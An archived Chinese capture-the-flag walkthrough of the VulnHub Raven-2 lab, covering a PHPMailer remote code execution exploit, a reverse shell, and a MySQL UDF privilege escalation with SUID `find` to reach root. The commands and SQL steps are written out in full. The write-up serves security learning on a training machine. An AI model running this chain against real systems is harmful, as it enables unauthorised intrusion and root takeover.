---
title: VulnHub-Raven-2
author: Y0n3er
blog_name: Y0n3er's Blog
blog_url: https://y0n3er.github.io/
source_url: https://y0n3er.github.io/2023/05/VulnHub-Raven-2
published_at: '2023-05-30'
archived_at: '2027-01-02'
category: 10-ctf-writeups
tags: []
summary: 靶机地址https://www.vulnhub.com/entry/raven-2,269/ flag—1扫描存活主机arp-scan -l通过靶机mac地址判断IP为192.168.75.135然后nmap扫一下，看看开放端口nmap
  -A -p- -v 192.168.75.135三个开放端口，然后dirsearc...
license: 版权归原作者所有
content_hash: sha256:1c9d0115487d2b123aaa48381eeca8959fecd6a6a4cf18f0e4387b94b3bf8a84
---

> **原文标题**：VulnHub-Raven-2
> **作者 / 博客**：Y0n3er（[Y0n3er's Blog](https://y0n3er.github.io/)）
> **原文链接**：<https://y0n3er.github.io/2023/05/VulnHub-Raven-2>
> **发布日期**：2023-05-30 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## 靶机地址

`https://www.vulnhub.com/entry/raven-2,269/`

## flag—1

扫描存活主机
`arp-scan -l`

![image-20230530151117902](./images/01.webp)

通过靶机mac地址判断IP为`192.168.75.135`然后nmap扫一下，看看开放端口
`nmap -A -p- -v 192.168.75.135`

![image-20230530151136092](./images/02.webp)

三个开放端口，然后dirsearch扫一下目录

![image-20230530151147237](./images/03.webp)

访问/vendor存在一个目录遍历漏洞，在PATH下找到flag1

![image-20230530151208411](./images/04.png)

## flag—2，3

访问README.md发现存在一个phpmailer服务，并且在VERSION下看的版本为5.2.16搜了一下18以下存在**PHPMailer远程命令执行漏洞**本来想手工利用，但是失败了，直接利用**searchsploit**搜索可以利用的漏洞
`searchsploit PHPMailer`

![image-20230530151222302](./images/05.webp)

将python那条exp拷贝出来，然后修改目标地址和反弹shell的地址以及上传的路径

```
cp /usr/share/exploitdb/exploits/php/webapps/40974.py /home/joker27/桌面
```

![image-20230530151238409](./images/06.webp)

然后执行exp生成后门文件
`python 40974.py`

![image-20230530151254251](./images/07.webp)

监听端口，先访问[http://192.168.75.135/contact.php生成后门文件，然后访问后门文件反弹成功](http://192.168.75.135/contact.php%E7%94%9F%E6%88%90%E5%90%8E%E9%97%A8%E6%96%87%E4%BB%B6%EF%BC%8C%E7%84%B6%E5%90%8E%E8%AE%BF%E9%97%AE%E5%90%8E%E9%97%A8%E6%96%87%E4%BB%B6%E5%8F%8D%E5%BC%B9%E6%88%90%E5%8A%9F)
使用python获得一个交互式shell
`python -c 'import pty;pty.spawn("/bin/bash")'`
查看权限，是一个www-data权限很低

![image-20230530151311480](./images/08.webp)

使用命令`find / -name "flag*"`直接搜索flag，查到flag2和3

![image-20230530151323212](./images/09.webp)

flag2直接命令打开就行，flag3是一张图片在web下访问`http://192.168.75.135/wordpress/wp-content/uploads/2018/11/flag3.png`即可得到，最后一个flag肯定就要提权了

## flag–4(udf提权)

以前只了解但是没玩过udf提权也是拿这个靶场练练
使用LinEnum.sh对Linux进行信息搜集，项目地址：`https://github.com/rebootuser/LinEnum`
利用python起一个临时web服务，python3下运行`python -m http.server`
服务默认端口8000，利用这个服务将LinEnum.sh文件上传到靶机上运行，这个方法在**Vulnhub——Ai-Web1**也有运用，不知道的可以参考我前面的文章，然后使用wget远程下载sh文件

![image-20230530151348411](./images/10.webp)

然后运行这个文件，需要加权运行

```sh
chmod +x LinEnum.sh
./LinEnum.sh
```

![image-20230530151402551](./images/11.webp)

出来的信息很多，发现mysql是在root下运行的，其实也可以执行命令`ps aux | grep root`查看以root运行的进程

![image-20230530151412795](./images/12.webp)

所以如果数据库版本不是很高(<= 5.7.14，5.6.32，5.5.51)就可以用udf来提权，就下来就是想办法得到数据库版本，最终在如下配置文件得到mysql的账号密码

![image-20230530151425953](./images/13.webp)

![image-20230530151438618](./images/14.webp)

连接数据库`mysql -uroot -pR@v3nSecurity`
查询数据库版本

![image-20230530151450089](./images/15.webp)

**查看 secure_file_priv 的值**
secure_file_priv 是用来限制 load dumpfile、into outfile、load_file() 函数在哪个目录下拥有上传或者读取文件的权限

```
show global variables like 'secure%';
     当 secure_file_priv 的值为 NULL ，表示限制 mysqld 不允许导入|导出，此时无法提权
     当 secure_file_priv 的值为 /tmp/ ，表示限制 mysqld 的导入|导出只能发生在 /tmp/ 目录下，此时可能也无法提权
     当 secure_file_priv 的值没有具体值时，表示不对 mysqld 的导入|导出做限制，此时可提权
```

![image-20230530151509989](./images/16.webp)

可以使用udf提权，并且导出没做限制，kali使用命令`searchsploit mysql` 找到利用exp

![image-20230530151520614](./images/17.webp)

将exp复制生成`.so`文件

```
cp /usr/share/exploitdb/exploits/linux/local/1518.c //home/joker27/桌面
gcc -g -c 1518.c
gcc -g -shared -o udf.so 1518.o -lc

参数含义
-g 生成调试信息
-c 编译（二进制）
-shared：创建一个动态链接库，输入文件可以是源文件、汇编文件或者目标文件。
-o：执行命令后的文件名
-lc：-l 库 c库名
```

同样用python的临时服务将`.so`文件上传到靶机，接下来的步骤就是自定义一个函数

```
use mysql

//创建一个表并且包含一个blob型(blob型用于储存大型二进制对象)的列
create table foo(line blob);

//将udf.so文件插入表中
insert into foo values(load_file('/var/www/html/udf.so'));

//将二进制数据导出到plugin目录下
select * from foo into dumpfile '/usr/lib/mysql/plugin/udf.so';

//创建自定义函数do_system，类型为integer，别名udf.so
create function do_system returns integer soname 'udf.so';

//查询是否创建成功
select * from mysql.func;

//利用自定义函数改变find命令权限
select do_system('chmod u+s /usr/bin/find');

//使用find提权
touch hello
find hello -exec "/bin/sh" \;
```

z这里再温习一遍find提权，就是随便查找一个文件，当然这个文件得存在，对查找到的利用参数`-exec`执行一个shell命令，由于find是以root运行的所以这个shell自然也就是root了

![image-20230530151533731](./images/18.webp)

![](./images/19.webp)
